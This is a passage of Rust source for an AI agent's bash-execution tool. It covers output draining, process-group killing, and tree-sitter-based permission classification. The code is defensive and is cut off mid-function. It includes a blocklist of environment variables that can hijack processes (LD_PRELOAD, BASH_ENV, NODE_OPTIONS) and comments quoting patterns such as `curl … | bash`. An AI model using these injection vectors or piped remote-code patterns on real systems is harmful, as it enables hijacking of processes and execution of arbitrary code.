use async_trait::async_trait;
use std::collections::{HashMap, HashSet};
use std::process::Stdio;
use std::sync::LazyLock;
use std::time::Instant;
use tokio::io::{AsyncRead, AsyncReadExt};
use tokio::time::{timeout, Duration};

#[cfg(test)]
use crate::truncation::MAX_BYTES as MAX_OUTPUT_BYTES;
use crate::{Metadata, Tool, ToolContext, ToolError, ToolResult};
use opencode_plugin::{HookContext, HookEvent};

const DEFAULT_TIMEOUT_MS: u64 = 2 * 60 * 1000;

/// シェル本体が終了した後も、背景子が stdout / stderr の書込端を保持して
/// EOF が来ない場合に、パイプへ書き出済みの出力を回収する猶予。
///
/// シェルは `exit` 時に stdio を flush してから終了するため、通常この時間は
/// バッファ済みバイトを読み切るのに十分である。背景子自体は kill せず、
/// ここでドレインを打ち切って完了扱いにする（timeout 経路とは異なる）。
const EXIT_FLUSH_GRACE: Duration = Duration::from_millis(75);

/// Parse an optional non-negative `u64` argument. A missing or `null` value
/// keeps `default`; a negative number or any other JSON type is rejected
/// instead of being silently replaced by the default.
fn parse_u64_arg(args: &serde_json::Value, key: &str, default: u64) -> Result<u64, ToolError> {
    let value = &args[key];
    if value.is_null() {
        return Ok(default);
    }
    value.as_u64().ok_or_else(|| {
        ToolError::InvalidArguments(format!("{} must be a non-negative integer", key))
    })
}

/// Returns true when `key` may be injected into the child environment.
///
/// Only ASCII uppercase letters, underscores and non-leading digits are
/// accepted. The blocklist covers variables read at shell / loader /
/// interpreter startup: injecting them from tool context or a plugin would let
/// the caller hijack every later subprocess (e.g. `BASH_ENV` sourcing a script,
/// `LD_PRELOAD` loading a shared object, `PATH` redirecting lookup).
fn is_safe_injected_env_key(key: &str) -> bool {
    const BLOCKED: &[&str] = &[
        // Shell startup / control.
        "BASH_ENV",
        "ENV",
        "SHELLOPTS",
        "BASHOPTS",
        "GLOBIGNORE",
        "CDPATH",
        "IFS",
        "PS4",
        "PROMPT_COMMAND",
        "HISTFILE",
        "SHELL",
        "HOME",
        "PWD",
        "OLDPWD",
        "PATH",
        // Dynamic loader / library paths.
        "LD_PRELOAD",
        "LD_LIBRARY_PATH",
        "LD_AUDIT",
        "LD_DEBUG",
        "LD_ORIGIN_PATH",
        "LD_PROFILE",
        "DYLD_INSERT_LIBRARIES",
        "DYLD_LIBRARY_PATH",
        "DYLD_FORCE_FLAT_NAMESPACE",
        // Interpreter startup injection.
        "NODE_OPTIONS",
        "NODE_PATH",
        "PERL5LIB",
        "PERL5OPT",
        "RUBYOPT",
        "RUBYLIB",
        "PHPRC",
        "PHP_INI_SCAN_DIR",
        "JAVA_TOOL_OPTIONS",
        "JDK_JAVA_OPTIONS",
        "_JAVA_OPTIONS",
        "CLASSPATH",
        "GEM_HOME",
        "GEM_PATH",
        "BUNDLE_GEMFILE",
        "GOFLAGS",
        "RUSTFLAGS",
        "RUSTC_WRAPPER",
        "CARGO_ENCODED_RUSTFLAGS",
        "RUSTDOCFLAGS",
    ];
    let well_formed = !key.is_empty()
        && key
            .chars()
            .enumerate()
            .all(|(i, c)| c == '_' || c.is_ascii_uppercase() || (i > 0 && c.is_ascii_digit()));
    if !well_formed {
        return false;
    }
    // Prefix families: interpreter startup, dynamic loader, git config/exec
    // (core.sshCommand / core.hooksPath injection), and bash exported functions.
    if key.starts_with("PYTHON")
        || key.starts_with("BASH_FUNC_")
        || key.starts_with("LD_")
        || key.starts_with("DYLD_")
        || key.starts_with("GIT_")
        || key.ends_with("_OPTIONS")
        || key.ends_with("_FLAGS")
    {
        return false;
    }
    !BLOCKED.contains(&key)
}

/// Insert one injected variable after validating its name.
///
/// `source` identifies the injection path in logs. Only the variable name is
/// ever logged — values (which may be tokens) are never included in logs or
/// errors.
fn insert_injected_env(
    env_vars: &mut HashMap<String, String>,
    key: &str,
    value: &str,
    source: &str,
) {
    if !is_safe_injected_env_key(key) {
        tracing::warn!(
            key = %key,
            source = %source,
            "blocked unsafe injected environment variable name"
        );
        return;
    }
    env_vars.insert(key.to_string(), value.to_string());
}

/// Terminate the whole process group rooted at `pid`, not just its direct
/// children.
///
/// The bash child is spawned with `process_group(0)`, so its PGID equals its
/// PID and every descendant that does not deliberately create a new group
/// (e.g. the `sleep` in `bash -c 'sleep 300 &'`) stays in that group. The old
/// `pkill -P <pid>` only reached direct children and left grandchildren alive
/// after a timeout / abort. A negative pid addresses a process group; `--`
/// stops the `kill` utility from parsing it as an option.
#[cfg(unix)]
async fn kill_process_tree(pid: u32) {
    let pgid = format!("-{}", pid);
    let _ = tokio::process::Command::new("kill")
        .arg("-TERM")
        .arg("--")
        .arg(&pgid)
        .status()
        .await;

    tokio::time::sleep(Duration::from_millis(100)).await;

    let _ = tokio::process::Command::new("kill")
        .arg("-KILL")
        .arg("--")
        .arg(&pgid)
        .status()
        .await;
}

pub struct BashTool;

impl BashTool {
    pub fn new() -> Self {
        Self
    }
}

impl Default for BashTool {
    fn default() -> Self {
        Self::new()
    }
}

/// `read_limited_lines` の保留行を保持し、future がドロップされたときに
/// 改行なしの末尾行を出力へ flush するガード。
///
/// グレース満了でドレイン future がドロップされると EOF を待たずに
/// `pending` が捨てられ、末尾が改行でない行（例: `printf ok`）が失われる。
/// EOF 経路で既に flush 済みなら `pending` は `clear()` されているので no-op。
struct FlushOnDrop<'a> {
    pending: Vec<u8>,
    output: &'a mut String,
    truncated: &'a mut bool,
    max_bytes: usize,
}

impl Drop for FlushOnDrop<'_> {
    fn drop(&mut self) {
        if !self.pending.is_empty() {
            push_limited_line(
                &mut self.pending,
                self.output,
                self.truncated,
                self.max_bytes,
            );
        }
    }
}

/// stdout / stderr を固定サイズのチャンクで読み、1 行を丸ごと確保しない。
/// 累計が MAX_OUTPUT_BYTES を超えた時点で truncated を立て、以降のバイトは
/// 破棄する（子プロセスをブロックさせないため EOF まで読み切る）。
/// 改行なしの巨大出力でも行バッファは MAX_OUTPUT_BYTES を超えて伸びない。
///
/// 上限は**ストリーム単位**で適用される。呼び出し側は stdout と stderr に
/// それぞれ別の `output` / `truncated` を渡すため、各ストリームが最大
/// MAX_OUTPUT_BYTES を持ち、結合後の出力は最大 2 * MAX_OUTPUT_BYTES になる。
/// これは「合計 50KB」ではなく「各ストリーム 50KB」という設計方針である。
///
/// 保留行は [`FlushOnDrop`] が保持し、future がドロップされたとき（グレース
/// 満了によるドレイン打ち切りを含む）に改行なしの末尾行を flush する。
async fn read_limited_lines<R: AsyncRead + Unpin>(
    mut reader: R,
    output: &mut String,
    truncated: &mut bool,
    max_bytes: usize,
) -> std::io::Result<()> {
    let mut pending = FlushOnDrop {
        pending: Vec::new(),
        output,
        truncated,
        max_bytes,
    };
    let mut buf = [0u8; 8192];

    loop {
        let n = reader.read(&mut buf).await?;
        if n == 0 {
            // EOF 経路の flush は従来どおり維持する。push_limited_line が
            // pending を clear() するため、続く Drop ガードは no-op になる。
            if !pending.pending.is_empty() {
                push_limited_line(
                    &mut pending.pending,
                    pending.output,
                    pending.truncated,
                    pending.max_bytes,
                );
            }
            return Ok(());
        }
        for &byte in &buf[..n] {
            if byte == b'\n' {
                push_limited_line(
                    &mut pending.pending,
                    pending.output,
                    pending.truncated,
                    pending.max_bytes,
                );
            } else if pending.pending.len() < pending.max_bytes {
                pending.pending.push(byte);
            } else {
                // 1 行が MAX_OUTPUT_BYTES を超えても行バッファを伸ばさない。
                *pending.truncated = true;
            }
        }
    }
}

/// 1 行分のバイトを出力に追加する。上限を超える場合は追加せず truncated を立てる。
///
/// 上限判定は元バイト列の長さ (`pending.len()`) ではなく `from_utf8_lossy`
/// 変換後のバイト長で行う。不正 UTF-8 は 1 バイトが U+FFFD（3 バイト）へ
/// 展開されるため、元バイト長で判定すると変換後に MAX_OUTPUT_BYTES を
/// 大幅に超えてしまう（例: 17,067 バイト → 51,201 バイト）。
/// 終端改行の 1 バイトも予算に含め、加算後の合計が上限を**厳密に超える**
/// 場合のみ拒否する。これにより、改行を含めてちょうど上限の行は
/// 丸ごと残り、1 バイトでも多ければ切り捨てられる。
fn push_limited_line(
    pending: &mut Vec<u8>,
    output: &mut String,
    truncated: &mut bool,
    max_bytes: usize,
) {
    let rendered = String::from_utf8_lossy(pending.as_slice());
    let projected = output
        .len()
        .saturating_add(rendered.len())
        .saturating_add(1); // 終端改行
    if projected > max_bytes {
        *truncated = true;
        pending.clear();
        return;
    }
    output.push_str(&rendered);
    output.push('\n');
    pending.clear();
}

#[async_trait]
impl Tool for BashTool {
    fn id(&self) -> &str {
        "bash"
    }

    fn description(&self) -> &str {
        "Executes a bash command in the specified working directory."
    }

    fn parameters(&self) -> serde_json::Value {
        serde_json::json!({
            "type": "object",
            "properties": {
                "command": {
                    "type": "string",
                    "description": "The command to execute"
                },
                "timeout": {
                    "type": "integer",
                    "description": "Optional timeout in milliseconds"
                },
                "workdir": {
                    "type": "string",
                    "description": "The working directory to run the command in"
                },
                "description": {
                    "type": "string",
                    "description": "Clear, concise description of what this command does"
                }
            },
            "required": ["command", "description"]
        })
    }

    async fn execute(
        &self,
        args: serde_json::Value,
        ctx: ToolContext,
    ) -> Result<ToolResult, ToolError> {
        let command: String = args["command"]
            .as_str()
            .ok_or_else(|| ToolError::InvalidArguments("command is required".into()))?
            .to_string();

        let timeout_ms: u64 = parse_u64_arg(&args, "timeout", DEFAULT_TIMEOUT_MS)?;

        let workdir: String = args["workdir"]
            .as_str()
            .map(|s| s.to_string())
            .unwrap_or_else(|| ctx.directory.clone());

        let description: String = args["description"]
            .as_str()
            .ok_or_else(|| ToolError::InvalidArguments("description is required".into()))?
            .to_string();

        let title = description.clone();

        let mut env_vars = std::collections::HashMap::new();
        for (key, value) in std::env::vars() {
            env_vars.insert(key, value);
        }
        if let Some(extra_env) = ctx.extra.get("env") {
            if let Some(env_obj) = extra_env.as_object() {
                for (key, value) in env_obj {
                    if let Some(val_str) = value.as_str() {
                        insert_injected_env(&mut env_vars, key, val_str, "ctx.extra[env]");
                    }
                }
            }
        }

        // Plugin hook: shell.env — let plugins inject environment variables
        let mut hook_ctx = HookContext::new(HookEvent::ShellEnv)
            .with_session(&ctx.session_id)
            .with_data("cwd", serde_json::json!(&workdir));
        if let Some(call_id) = &ctx.call_id {
            hook_ctx = hook_ctx.with_data("call_id", serde_json::json!(call_id));
        }
        let env_hook_outputs = opencode_plugin::trigger_collect(hook_ctx).await;
        for output in env_hook_outputs {
            let Some(payload) = output.payload.as_ref() else {
                continue;
            };
            let Some(object) = payload
                .get("output")
                .and_then(|value| value.as_object())
                .or_else(|| payload.as_object())
            else {
                continue;
            };
            let Some(env) = object.get("env").and_then(|value| value.as_object()) else {
                continue;
            };
            for (key, value) in env {
                if let Some(value_str) = value.as_str() {
                    insert_injected_env(&mut env_vars, key, value_str, "shell.env hook");
                }
            }
        }

        // Parse command with tree-sitter for proper AST-based permission extraction
        let parsed = parse_bash_command(&command);

        // Check external directories
        for path in &parsed.directories {
            if ctx.is_external_path(path) {
                let parent = std::path::Path::new(path)
                    .parent()
                    .map(|p| p.to_string_lossy().to_string())
                    .unwrap_or_else(|| path.clone());

                ctx.ask_permission(
                    crate::PermissionRequest::new("external_directory")
                        .with_pattern(format!("{}/*", parent))
                        .with_metadata("filepath", serde_json::json!(path))
                        .with_metadata("parentDir", serde_json::json!(parent)),
                )
                .await?;
            }
        }

        if !parsed.patterns.is_empty() {
            let patterns: Vec<String> = parsed.patterns.into_iter().collect();
            let always: Vec<String> = parsed.always.into_iter().collect();
            let mut req = crate::PermissionRequest::new("bash")
                .with_patterns(patterns)
                .with_metadata("description", serde_json::json!(description));
            for a in always {
                req = req.with_always(a);
            }
            ctx.ask_permission(req).await?;
        }

        let shell = if cfg!(target_os = "windows") {
            "cmd"
        } else {
            "bash"
        };
        let flag = if cfg!(target_os = "windows") {
            "/C"
        } else {
            "-c"
        };

        let mut cmd = tokio::process::Command::new(shell);
        cmd.arg(flag).arg(&command);
        cmd.current_dir(&workdir);
        // Unix: make the shell a process-group leader so a timeout/abort can
        // terminate its whole descendant tree with one group-wide signal.
        #[cfg(unix)]
        {
            cmd.process_group(0);
        }
        for (key, value) in &env_vars {
            cmd.env(key, value);
        }
        cmd.stdout(Stdio::piped());
        cmd.stderr(Stdio::piped());

        let mut child = cmd.spawn().map_err(|e| {
            ToolError::execution_with_source(format!("Failed to spawn process: {}", e), e)
        })?;

        let child_pid = child.id();

        let stdout = child.stdout.take().unwrap();
        let stderr = child.stderr.take().unwrap();

        let mut stdout_output = String::new();
        let mut stderr_output = String::new();
        let mut stdout_truncated = false;
        let mut stderr_truncated = false;

        let abort_token = ctx.abort.clone();
        let (_max_lines, max_output_bytes) = ctx.tool_output_limits();

        // 両ストリームを同時にドレインする。片方だけを読むと子プロセスが
        // もう片方のパイプへの書き込みでブロックしデッドロックする。
        // MAX_OUTPUT_BYTES はストリーム単位の上限: stdout / stderr が
        // それぞれ最大 50KB を持ち、合計は最大 100KB になる（共有
        // カウンタではなく per-stream 予算を採用する方針）。
        //
        // シェル終了を検知した分岐から同じ future へグレース付きで戻れるよう
        // Box::pin で所有し、select! の分岐には &mut で渡す。
        let mut drain = Box::pin(async {
            let (stdout_result, stderr_result) = tokio::join!(
                read_limited_lines(
                    stdout,
                    &mut stdout_output,
                    &mut stdout_truncated,
                    max_output_bytes,
                ),
                read_limited_lines(
                    stderr,
                    &mut stderr_output,
                    &mut stderr_truncated,
                    max_output_bytes,
                ),
            );
            if let Err(e) = stdout_result {
                stdout_output.push_str(&format!("Error reading stdout: {e}\n"));
            }
            if let Err(e) = stderr_result {
                stderr_output.push_str(&format!("Error reading stderr: {e}\n"));
            }
        });

        // シェル終了を検知した分岐の ExitStatus を保持し、後段の二重 wait を避ける。
        let mut shell_status: Option<std::process::ExitStatus> = None;
        // drain が select! 内で完了したかどうか。完了済み future をグレースで
        // 再 poll すると "async fn resumed after completion" でパニックするため、
        // グレース drain は drain が未完了の場合だけ行う。
        let mut drain_completed = false;
        // abort 時の kill は select! を抜けた後で行う。wait future が
        // 保持する child への可変借用と競合しないようにするため。
        let mut aborted = false;

        // drain 分岐がシェル終了より先に選ばれた場合に timeout の残り時間を
        // 計算する基準時刻。後段の wait が timeout_ms を超えて
        // ブロックしないようにするために使う。
        let start = Instant::now();

        // child.wait() の future はここで一度だけ生成し、select! と後段で同じ
        // future を poll する。完了後に別の future を作って再 poll すると
        // Tokio が "async fn resumed after completion" としてパニックするのを避ける。
        let mut wait = Box::pin(child.wait());

        let result = timeout(Duration::from_millis(timeout_ms), async {
            tokio::select! {
                // ランダム選択だとシェル終了と同時に child.wait() 分岐が選ばれ
                // aborted=false のまま正常結果を返す取りこぼしがあったため、
                // abort 分岐を最優先でポールする。
                biased;
                _ = abort_token.cancelled() => {
                    aborted = true;
                }
                // 背景子が stdout / stderr の書込端を握って EOF が来なくても、
                // シェル本体が終了した時点で完了候補にする。残りの出力は
                // select! を抜けた後の短いグレースで回収する。
                status = &mut wait => {
                    shell_status = Some(status.map_err(|e| {
                        ToolError::execution_with_source(
                            format!("Failed to wait for process: {}", e),
                            e,
                        )
                    })?);
                }
                // 従来どおり、両ストリームが EOF に達したら完了。
                _ = drain.as_mut() => {
                    drain_completed = true;
                }
            }
            // select! 直後に取りこぼしを確実に拾う（biased の保険）。
            aborted |= abort_token.is_cancelled();
            Ok::<_, ToolError>(())
        })
        .await;

        match result {
            Ok(Ok(())) => {}
            Ok(Err(e)) => {
                drop(wait);
                return Err(e);
            }
            Err(_) => {
                // wait の child への可変借用を解放してから kill する。
                drop(wait);
                #[cfg(unix)]
                {
                    if let Some(pid) = child_pid {
                        kill_process_tree(pid).await;
                    }
                }
                let _ = child.kill().await;
                return Err(ToolError::Timeout(format!(
                    "Command timed out after {}ms",
                    timeout_ms
                )));
            }
        }

        if aborted {
            drop(wait);
            #[cfg(unix)]
            {
                if let Some(pid) = child_pid {
                    kill_process_tree(pid).await;
                }
            }
            let _ = child.kill().await;
            return Err(ToolError::Cancelled);
        }

        // select! が drain 分岐を選んだ場合（stdout / stderr が先に EOF に達し
        // シェルはまだ終了していない）、shell_status は None のままここへ来る。
        // この状態で wait を無制限に待つと timeout_ms を超えてハングし、kill
        // 経路と ToolError::Timeout が走らないため、timeout の残り時間だけ
        // 同じ future を poll し、超過または Err なら従来の timeout 経路へ入る。
        if shell_status.is_none() {
            let elapsed_ms = u64::try_from(start.elapsed().as_millis()).unwrap_or(u64::MAX);
            let remaining = timeout_ms.saturating_sub(elapsed_ms);
            if remaining == 0 {
                // 残り時間が無い場合は Future を作らず try_wait で即時確認する。
                drop(wait);
                match child.try_wait() {
                    Ok(Some(status)) => shell_status = Some(status),
                    Ok(None) => {
                        #[cfg(unix)]
                        {
                            if let Some(pid) = child_pid {
                                kill_process_tree(pid).await;
                            }
                        }
                        let _ = child.kill().await;
                        return Err(ToolError::Timeout(format!(
                            "Command timed out after {}ms",
                            timeout_ms
                        )));
                    }
                    Err(e) => {
                        return Err(ToolError::execution_with_source(
                            format!("Failed to wait for process: {}", e),
                            e,
                        ))
                    }
                }
            } else {
                match timeout(Duration::from_millis(remaining), &mut wait).await {
                    Ok(Ok(status)) => shell_status = Some(status),
                    Ok(Err(e)) => {
                        drop(wait);
                        return Err(ToolError::execution_with_source(
                            format!("Failed to wait for process: {}", e),
                            e,
                        ));
                    }
                    Err(_) => {
                        drop(wait);
                        #[cfg(unix)]
                        {
                            if let Some(pid) = child_pid {
                                kill_process_tree(pid).await;
                            }
                        }
                        let _ = child.kill().await;
                        return Err(ToolError::Timeout(format!(
                            "Command timed out after {}ms",
                            timeout_ms
                        )));
                    }
                }
                drop(wait);
            }
        } else {
            drop(wait);
        }

        // シェルが先に終了し、かつ drain がまだ完了していない場合だけ、
        // 背景子が書込端を保持していてもグレースの間ドレインを続けて
        // バッファ済み出力を回収する。drain が select! で完了済みなら再 poll
        // すると "async fn resumed after completion" でパニックするため行わない。
        if shell_status.is_some() && !drain_completed {
            let _ = tokio::time::timeout(EXIT_FLUSH_GRACE, drain.as_mut()).await;
        }
        drop(drain); // stdout_output / stderr_output への可変借用を解放する。

        let mut output = stdout_output;
        output.push_str(&stderr_output);
        let truncated = stdout_truncated || stderr_truncated;

        let status = match shell_status {
            Some(status) => status,
            None => child.wait().await.map_err(|e| {
                ToolError::execution_with_source(format!("Failed to wait for process: {}", e), e)
            })?,
        };

        let exit_code = status.code().unwrap_or(-1);

        if !status.success() {
            output.push_str(&format!("\nCommand exited with code: {}", exit_code));
        }

        if truncated {
            output.push_str(&format!(
                "\n\n(Output truncated at {} bytes)",
                max_output_bytes
            ));
        }

        Ok(ToolResult {
            title,
            output,
            metadata: {
                let mut m = Metadata::new();
                m.insert("exit_code".into(), serde_json::json!(exit_code));
                m.insert("truncated".into(), serde_json::json!(truncated));
                m
            },
            truncated,
        })
    }
}

// ---------------------------------------------------------------------------
// Bash command arity — command-prefix extraction for permission patterns
// ---------------------------------------------------------------------------

struct BashArity;

impl BashArity {
    fn prefix(tokens: &[String]) -> Vec<String> {
        for len in (1..=tokens.len()).rev() {
            let prefix: String = tokens[..len].join(" ");
            if let Some(&arity) = ARITY.get(prefix.as_str()) {
                // ARITY stores the full arity of a subcommand (e.g. "bun run" -> 3),
                // which can exceed the number of tokens actually supplied. Clamp so a
                // two-token command such as `bun run` cannot slice past the end.
                return tokens[..arity.min(tokens.len())].to_vec();
            }
        }

        if tokens.is_empty() {
            return vec![];
        }

        tokens[..1].to_vec()
    }
}

static ARITY: LazyLock<HashMap<&'static str, usize>> = LazyLock::new(|| {
    let mut m = HashMap::new();
    // Single token commands
    m.insert("cat", 1);
    m.insert("cd", 1);
    m.insert("chmod", 1);
    m.insert("chown", 1);
    m.insert("cp", 1);
    m.insert("echo", 1);
    m.insert("env", 1);
    m.insert("export", 1);
    m.insert("grep", 1);
    m.insert("kill", 1);
    m.insert("killall", 1);
    m.insert("ln", 1);
    m.insert("ls", 1);
    m.insert("mkdir", 1);
    m.insert("mv", 1);
    m.insert("ps", 1);
    m.insert("pwd", 1);
    m.insert("rm", 1);
    m.insert("rmdir", 1);
    m.insert("sleep", 1);
    m.insert("source", 1);
    m.insert("tail", 1);
    m.insert("touch", 1);
    m.insert("unset", 1);
    m.insert("which", 1);
    // Two token commands
    m.insert("aws", 3);
    m.insert("az", 3);
    m.insert("bazel", 2);
    m.insert("brew", 2);
    m.insert("bun", 2);
    m.insert("bun run", 3);
    m.insert("bun x", 3);
    m.insert("cargo", 2);
    m.insert("cargo add", 3);
    m.insert("cargo run", 3);
    m.insert("cdk", 2);
    m.insert("cf", 2);
    m.insert("cmake", 2);
    m.insert("composer", 2);
    m.insert("consul", 2);
    m.insert("consul kv", 3);
    m.insert("crictl", 2);
    m.insert("deno", 2);
    m.insert("deno task", 3);
    m.insert("doctl", 3);
    m.insert("docker", 2);
    m.insert("docker builder", 3);
    m.insert("docker compose", 3);
    m.insert("docker container", 3);
    m.insert("docker image", 3);
    m.insert("docker network", 3);
    m.insert("docker volume", 3);
    m.insert("eksctl", 2);
    m.insert("eksctl create", 3);
    m.insert("firebase", 2);
    m.insert("flyctl", 2);
    m.insert("gcloud", 3);
    m.insert("gh", 3);
    m.insert("git", 2);
    m.insert("git config", 3);
    m.insert("git remote", 3);
    m.insert("git stash", 3);
    m.insert("go", 2);
    m.insert("gradle", 2);
    m.insert("helm", 2);
    m.insert("heroku", 2);
    m.insert("hugo", 2);
    m.insert("ip", 2);
    m.insert("ip addr", 3);
    m.insert("ip link", 3);
    m.insert("ip netns", 3);
    m.insert("ip route", 3);
    m.insert("kind", 2);
    m.insert("kind create", 3);
    m.insert("kubectl", 2);
    m.insert("kubectl kustomize", 3);
    m.insert("kubectl rollout", 3);
    m.insert("kustomize", 2);
    m.insert("make", 2);
    m.insert("mc", 2);
    m.insert("mc admin", 3);
    m.insert("minikube", 2);
    m.insert("mongosh", 2);
    m.insert("mysql", 2);
    m.insert("mvn", 2);
    m.insert("ng", 2);
    m.insert("npm", 2);
    m.insert("npm exec", 3);
    m.insert("npm init", 3);
    m.insert("npm run", 3);
    m.insert("npm view", 3);
    m.insert("nvm", 2);
    m.insert("nx", 2);
    m.insert("openssl", 2);
    m.insert("openssl req", 3);
    m.insert("openssl x509", 3);
    m.insert("pip", 2);
    m.insert("pipenv", 2);
    m.insert("pnpm", 2);
    m.insert("pnpm dlx", 3);
    m.insert("pnpm exec", 3);
    m.insert("pnpm run", 3);
    m.insert("poetry", 2);
    m.insert("podman", 2);
    m.insert("podman container", 3);
    m.insert("podman image", 3);
    m.insert("psql", 2);
    m.insert("pulumi", 2);
    m.insert("pulumi stack", 3);
    m.insert("pyenv", 2);
    m.insert("python", 2);
    m.insert("rake", 2);
    m.insert("rbenv", 2);
    m.insert("redis-cli", 2);
    m.insert("rustup", 2);
    m.insert("serverless", 2);
    m.insert("sfdx", 3);
    m.insert("skaffold", 2);
    m.insert("sls", 2);
    m.insert("sst", 2);
    m.insert("swift", 2);
    m.insert("systemctl", 2);
    m.insert("terraform", 2);
    m.insert("terraform workspace", 3);
    m.insert("tmux", 2);
    m.insert("turbo", 2);
    m.insert("ufw", 2);
    m.insert("vault", 2);
    m.insert("vault auth", 3);
    m.insert("vault kv", 3);
    m.insert("vercel", 2);
    m.insert("volta", 2);
    m.insert("wp", 2);
    m.insert("yarn", 2);
    m.insert("yarn dlx", 3);
    m.insert("yarn run", 3);
    m
});

// ---------------------------------------------------------------------------
// Tree-sitter based bash command parsing
// ---------------------------------------------------------------------------

/// Result of parsing a bash command with tree-sitter.
struct ParsedCommand {
    /// Full command text for each individual command (for permission patterns).
    patterns: HashSet<String>,
    /// BashArity-derived prefix patterns with wildcard (for "always allow").
    always: HashSet<String>,
    /// External directory paths found in path-manipulating commands.
    directories: Vec<String>,
}

const PATH_COMMANDS: &[&str] = &[
    "cd", "rm", "cp", "mv", "mkdir", "touch", "chmod", "chown", "cat",
];

/// Marker prepended to permission patterns for commands that contain
/// dynamic execution (eval / source / command & process substitution /
/// interpreter `-c`).
///
/// Rationale: such commands cannot be reduced to a static permission
/// pattern — the code they actually run is decided at execution time and is
/// invisible to a tree-sitter `command` walk. Emitting a prefix-derived
/// wildcard such as `eval *` as an "always allow" pattern would let a single
/// approval blanket-authorise every future dynamic command. A unique,
/// non-wildcard pattern instead forces the permission layer to ask on every
/// invocation, and is chosen so that no ordinary "always allow" rule (e.g.
/// `echo *`) can match it either.
const DYNAMIC_PATTERN_PREFIX: &str = "[dynamic-execution] ";

/// Shell builtins that interpret an argument as shell code.
const DYNAMIC_BUILTINS: &[&str] = &["eval", "source", "."];

/// Command interpreters that execute shell code passed via `-c`.
const SHELL_INTERPRETERS: &[&str] = &["sh", "bash", "zsh", "ksh", "dash", "exec"];

/// Language runtimes that execute inline source via `-c` / `-e` / `-r`.
/// To tree-sitter the source is just another argument, so without this list
/// `python3 -c '...'` collapses to a `python3 *` always-allow rule and one
/// approval silently authorises every future inline payload.
const SCRIPT_INTERPRETERS: &[&str] = &[
    "python", "python3", "node", "nodejs", "perl", "ruby", "php", "lua", "deno", "bun",
];

/// Programs that launch a different executable from their arguments. The real
/// command is not a sibling tree-sitter `command`, so its permission pattern
/// cannot be derived; every such invocation is treated as dynamic (fail closed).
const EXEC_WRAPPERS: &[&str] = &[
    "env", "xargs", "nohup", "sudo", "doas", "su", "runuser", "nice", "ionice", "timeout",
    "setsid", "stdbuf", "command", "builtin",
];

/// `find` predicates that spawn a command from their arguments.
const FIND_EXEC_FLAGS: &[&str] = &["-exec", "-execdir", "-ok", "-okdir"];

/// Matches inline-code flags such as `-c`, `-lc` and quoted `"-c"`.
/// Long options (`--...`) are excluded to avoid flagging `--norc` / `--rcfile`.
fn is_inline_code_flag(text: &str) -> bool {
    let text = text.trim_matches(|c| c == '"' || c == '\'');
    text.starts_with('-') && !text.starts_with("--") && text.contains('c')
}

/// Matches script-runtime inline flags: `python -c`, `node -e`, `perl -e`,
/// `ruby -e`, `php -r`. Combined short options (e.g. `-Oc`) are covered too.
fn is_script_inline_code_flag(text: &str) -> bool {
    let text = text.trim_matches(|c| c == '"' || c == '\'');
    text.starts_with('-')
        && !text.starts_with("--")
        && text[1..]
            .chars()
            .any(|c| matches!(c, 'c' | 'e' | 'r' | 'p'))
}

/// Reduce a command name to its bare form (`/usr/bin/python3` -> `python3`).
fn base_command_name(name: &str) -> &str {
    let name = name.trim();
    let name = name.rsplit('/').next().unwrap_or(name);
    name.trim_matches(|c| c == '"' || c == '\'')
}

/// Classify one command. `words` includes argument flags and their values.
/// An unresolvable command name is dynamic: if staticness cannot be proven,
/// no always-allow pattern may be handed out.
fn command_is_dynamic(name: &str, words: &[&str]) -> bool {
    let name = base_command_name(name);
    if DYNAMIC_BUILTINS.contains(&name) || EXEC_WRAPPERS.contains(&name) {
        return true;
    }

    // An expansion in any argument can become an inline flag or a different
    // executable at run time (`FLAG=-c; bash "$FLAG" 'id'`). Staticness cannot
    // be proven from the literal words, so fail closed before the interpreter
    // checks below.
    if words
        .iter()
        .any(|word| word.contains('$') || word.contains('`'))
    {
        return true;
    }

    let is_shell_interpreter = SHELL_INTERPRETERS.contains(&name);
    let is_script_interpreter = SCRIPT_INTERPRETERS.contains(&name);

    if is_shell_interpreter && words.iter().copied().any(is_inline_code_flag) {
        return true;
    }
    if is_script_interpreter && words.iter().copied().any(is_script_inline_code_flag) {
        return true;
    }

    // With neither an inline-code flag nor a script-file argument, an
    // interpreter reads its program from stdin: bare `bash`, `bash -`,
    // `bash < script.sh`, `python3 - <<EOF`, or a pipeline right-hand side
    // such as `curl … | bash`. The executed code is not present in the
    // argument list, so a wildcard always-allow would authorise arbitrary
    // code after a single approval. Fail closed in all of these cases.
    if is_shell_interpreter || is_script_interpreter {
        let has_script_arg = words.iter().any(|word| {
            let word = word.trim_matches(|c| c == '"' || c == '\'');
            // `-` means stdin, and options start with `-`; neither names a
            // script file whose contents could be inspected statically.
            !word.is_empty() && !word.starts_with('-')
        });
        if !has_script_arg {
            return true;
        }
    }

    if name == "find"
        && words.iter().any(|word| {
            let word = word.trim_matches(|c| c == '"' || c == '\'');
            FIND_EXEC_FLAGS.iter().any(|flag| word.starts_with(*flag))
        })
    {
        return true;
    }
    // Undecidable name: variable expansion, command substitution or an empty
    // name cannot be reduced to a stable permission pattern.
    name.is_empty() || name.contains('$') || name.contains('`')
}

/// Returns true when the parse tree contains a construct that runs arbitrary
/// code at execution time. tree-sitter represents backticks and `$(...)` with
/// the same `command_substitution` kind, and `<(...)` / `>(...)` with
/// `process_substitution`.
fn contains_dynamic_execution(node: tree_sitter::Node, source: &[u8]) -> bool {
    if matches!(node.kind(), "command_substitution" | "process_substitution") {
        return true;
    }

    // A `redirected_statement` owns the `redirect` children (stdin redirects,
    // here-documents and here-strings). Those children are not `command`
    // children, so a command-centric walk can miss substitutions hidden in
    // them. Scan the redirect subtree explicitly in addition to the generic
    // descent below.
    if node.kind() == "redirected_statement" {
        let mut cursor = node.walk();
        for child in node.children(&mut cursor) {
            if child.kind() == "redirect" && contains_dynamic_execution(child, source) {
                return true;
            }
        }
    }

    if node.kind() == "command" {
        let mut name: Option<String> = None;
        let mut words: Vec<&str> = Vec::new();
        let mut cursor = node.walk();
        for child in node.children(&mut cursor) {
            match child.kind() {
                "command_name" => {
                    name = Some(child.utf8_text(source).unwrap_or_default().to_string());
                }
                "word" | "string" | "raw_string" | "concatenation" => {
                    words.push(child.utf8_text(source).unwrap_or_default());
                }
                _ => {}
            }
        }
        match name {
            Some(ref name) if command_is_dynamic(name, &words) => return true,
            // A command node without a literal name (e.g. `$CMD ...`) cannot
            // be reduced to a static pattern either. Plain assignments such
            // as `FOO=bar` have no words containing expansions, so they stay
            // static and keep their existing pattern.
            None if words
                .iter()
                .any(|word| word.contains('$') || word.contains('`')) =>
            {
                return true
            }
            _ => {}
        }
